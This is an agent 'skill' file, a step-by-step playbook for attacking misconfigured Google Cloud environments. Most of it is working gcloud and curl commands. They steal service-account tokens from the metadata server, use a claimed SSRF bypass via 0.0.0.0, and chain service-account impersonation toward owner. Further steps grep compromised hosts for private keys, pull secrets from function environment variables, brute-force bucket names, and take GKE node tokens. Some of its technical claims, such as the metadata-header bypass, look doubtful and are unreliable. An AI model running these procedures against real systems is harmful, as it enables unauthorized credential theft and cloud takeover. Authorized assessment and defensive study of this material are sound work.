---
name: gcp-misconfig
description: GCP misconfig hunting: IAM, metadata, tokens, buckets
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos]
tags: [gcp, cloud, iam, misconfig, metadata, token, gcs, gke]
related_skills: [cloud-sec, ssrf-cloud-deepdive, container-escape]
---

# GCP Misconfiguration Hunting

## When to Use
- Attacking GCP environments during cloud assessments: identity exposure, IAM escalation, metadata leaks, public storage.
- You have some GCP credentials (a key file, an instance token, gcloud auth) and need to map what they can reach.
- Target infrastructure is GCP (compute, functions, run, GKE, GCS) and you're looking for leaked secrets or privilege escalation paths.

## Procedure

### 1. Enumerate current identity and access
```bash
gcloud auth list                                  # active identities on box
gcloud config list                                # project / region in scope
gcloud auth print-access-token                    # token for current creds
TOKEN=$(curl -s -H "Metadata-Flavor: Google" \
  "http://0.0.0.0/computeMetadata/v1/instance/service-accounts/default/token" | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" https://cloudresourcemanager.googleapis.com/v1/projects
```
Test IAM visibility with getIamPolicy:
```bash
gcloud projects get-iam-policy PROJECT_ID --format=json
gcloud iam service-accounts list --project=PROJECT_ID
```
*Check:* Which roles are bound to the current identity? Look for `roles/iam.serviceAccountTokenCreator`, `roles/iam.serviceAccountUser`, `roles/owner`, or wildcards — each is a lead. Record the identity email and project for every step's output.

### 2. Service account impersonation chains
```bash
# getAccessToken on any SA you can actAs:
gcloud iam service-accounts get-access-token \
  --iam-account=SA@PROJECT.iam.gserviceaccount.com
# Sign arbitrary payloads (signBlob perm):
gcloud iam service-accounts sign-jwt \
  --iam-account=SA@PROJECT.iam.gserviceaccount.com \
  --claims-file=claims.json --output=signed.jwt
# Full actAs chain exploration:
gcloud projects get-iam-policy PROJECT_ID \
  --flatten="bindings[].members" --format="table(bindings.role, bindings.members)" | grep serviceAccount
```
*Check:* Build an escalation graph: for every SA the identity can actAs, repeat step 1 with the minted token. Two hops (user SA → admin SA) often reach owner. Save the chain as `chain_identity→sa1→sa2.md`.

### 3. Compute metadata service abuse
- Old-style VMs respond to `http://0.0.0.0/computeMetadata/v1/` (no Host header check); hardened ones require `169.254.169.254` with `Metadata-Flavor: Google`.
- SSRF from a VM instance: always try the `0.0.0.0` form first — it bypasses the flavor-check mitigation.
```bash
curl -s -H "Metadata-Flavor: Google" "http://0.0.0.0/computeMetadata/v1/instance/?recursive=true"
```
*Check:* `recursive=true` dumps service-account tokens, startup scripts (often containing keys), and custom attributes in one call. Feed any token straight into step 2. Note whether the response came back — the 0.0.0.0 vs 169.254.169.254 difference itself is a finding (legacy metadata endpoint enabled).

### 4. Hunt service account key material
```bash
# env vars / code on compromised hosts and function sources
env | grep -iE 'GOOGLE|GCP|SERVICE_ACCOUNT'
grep -rE 'private_key|"type":\s*"service_account"' /var/lib /opt /srv 2>/dev/null
# Cloud Functions / Cloud Run source env leaks
gcloud functions list --project=PROJECT_ID
gcloud functions describe FUNC --project=PROJECT_ID --format=json | jq .environmentVariables
gcloud run services describe SVC --project=PROJECT_ID --format=json | jq '.spec.template.spec.containers[].env'
```
*Check:* A raw JSON key file beats a token — it doesn't expire. Verify with `gcloud auth activate-service-account --key-file=k.json && gcloud auth list`. Strip newlines from `private_key` (the `\n` literals) before using it.

### 5. GCS bucket enumeration and public policies
```bash
gcloud storage buckets list --project=PROJECT_ID 2>/dev/null || \
  for p in PROJECT_ID project PROJECT; do curl -s "https://storage.googleapis.com/storage/v1/b?project=$p" -H "Authorization: Bearer $TOKEN"; done
# IAM on buckets — allUsers / allAuthenticatedUsers:
gcloud storage buckets get-iam-policy gs://BUCKET
curl -s https://storage.googleapis.com/BUCKET | head -50   # listContents if public
```
Use **GCPBucketary** (https://github.com/GoSecure/GCPBucketary) to brute-force bucket names across permutations of org name + keywords — GCS names are globally unique, so no auth is needed to *detect* a bucket exists (403 vs 404 distinction).
*Check:* Any bucket with `allUsers` reader binding or public ACL is dumpable: `gcloud storage ls -r gs://BUCKET` then grep dumps for keys/tokens/SQL dumps.

### 6. GKE workload identity and role chains
```bash
gcloud container clusters list --project=PROJECT_ID
gcloud container clusters describe CLUSTER --region=REGION --format=json \
  | jq '.nodeConfig.workloadMetadataConfig, .workloadIdentityConfig'
```
*Check:* Clusters running with legacy metadata endpoints (no `GKE_METADATA_SERVER`) expose node SA tokens to any pod — cross-reference with step 3. Workload-identity bindings (`roles/iam.workloadIdentityUser` on KSA members) can let an attacker in one namespace mint another team's SA token.

## Pitfalls
- `Metadata-Flavor: Google` header is required on hardened instances but proxies/SSRF tools often strip custom headers — check both with and without.
- Tokens minted via getAccessToken are hourly-expiring; copy `gcloud config` project context before switching identities or calls silently hit the wrong project.
- `signJwt` output is already a usable bearer-ish credential for some APIs but NOT a standard access token — exchange or verify scope first.
- Bucket listing needs `storage.buckets.list` on the project; without it, fall back to Bucketary name brute-force (public, unauthenticated).
- Cloud Run env vars appear only in `describe` output with the right IAM (run.services.get) — a 403 here is itself a mapping signal, not a dead end.
- Quota: metadata token endpoint rate-limits; cache tokens per identity instead of re-fetching per curl.

## Verification (MANDATORY)
- **Fresh reproduce:** rerun the full chain from a clean shell in sequence order (identity → impersonation → data access) and capture raw output of each command; each finding must show the exact request and response.
- **Negative control:** repeat the finding with a stripped-down credential (e.g. no-identity token or removing the critical role in a cloned policy) and confirm the call fails with the expected 403 — proves the access came from the misconfig, not ambient auth.
- **60s artifact check:** within 60s of the final run, confirm artifacts on disk: token/chain notes, dumped bucket listing, and the exact finding evidence files exist and are non-empty; delete every rejected-lead artifact so only confirmed findings remain.
- Verdict per finding: **CONFIRMED** (reproduced + negative control) or **REJECTED** (deleted).

## Handoff
- `cloud-sec` — broader multi-cloud misconfig sweep (AWS/Azure parity checks).
- `ssrf-cloud-deepdive` — turning app-layer SSRF into metadata service reads (step 3 source).
- `container-escape` — GKE pod → node token theft feeding step 6.
- `bug-bounty-reporting` — write up confirmed findings with repro steps.
